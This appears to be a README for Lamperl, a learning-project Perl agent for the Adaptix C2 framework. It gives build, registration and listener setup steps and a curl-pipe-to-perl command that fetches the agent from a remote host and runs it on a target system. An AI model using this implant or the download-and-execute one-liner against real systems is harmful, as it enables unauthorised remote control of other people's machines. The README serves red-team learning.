
Lamperl is a Linux agent for the Adaptix C2 written in Perl. It was created as a learning project and to gain experience developing for the Adaptix framework, and is documented more thoroughly in the following blog post.

[https://p0142.github.io/posts/lamperlv1/](https://p0142.github.io/posts/lamperlv1/)

I wouldn't actually use this in its current state, there's a lot of debug printing that exists to showcase how the traffic it's sending looks and how the communication flow works.

This is the v1 iteration, which can connect to the C2 server and handle `cd`, `pwd`, and running commands with `run`.

## Installation

### Prerequisites

- **Adaptix C2 Framework** installed and configured
- **Go 1.18+** for building extenders
- **Perl** with core modules

### Build & Install

1. **Build the HTTP Listener**:
   ```bash
   cd lamperl_listener_http
   make
   ```
   Copy `dist/` contents to `AdaptixC2/dist/extenders/lamperl_listener_http/`

2. **Build the Agent**:
   ```bash
   cd lamperl_agent
   make
   ```
   Copy `dist/` contents to `AdaptixC2/dist/extenders/lamperl_agent/`

3. **Register Extenders**:
   Edit `AdaptixC2/profile.json` and add:
   ```json
   "extenders": [
       "extenders/lamperl_listener_http/config.json",
       "extenders/lamperl_agent/config.json"
   ]
   ```

4. **Restart Adaptix C2**:
   The agent should be loaded automatically.


## Configuration

### Listener Configuration

Create a new HTTP listener in Adaptix with:
- **Bind Address**: Interface to listen on (0.0.0.0 for all)
- **Port**: TCP port for C2 communication (default: 8080)
- **Callback Address**: External IP:Port for agent connections
- **Api Path**: `/api/test`, The path the agent will beacon to.

### Agent Generation

1. In Adaptix create a lamperl listener
2. Right click the listener -> Generate Agent
3. Save the agent somewhere
4. Deploy `lamperl.pl` to target system, this can be done with by hosting the file on a web server, curl, and pipe:
```sh
curl http://192.168.50.50/lamperl.pl | perl
```


## Credits

- **Inspiration**: [PaperShell](https://github.com/ArturLukianov/PaperShell)
- **Framework**: [Adaptix C2](https://github.com/Adaptix-Framework)
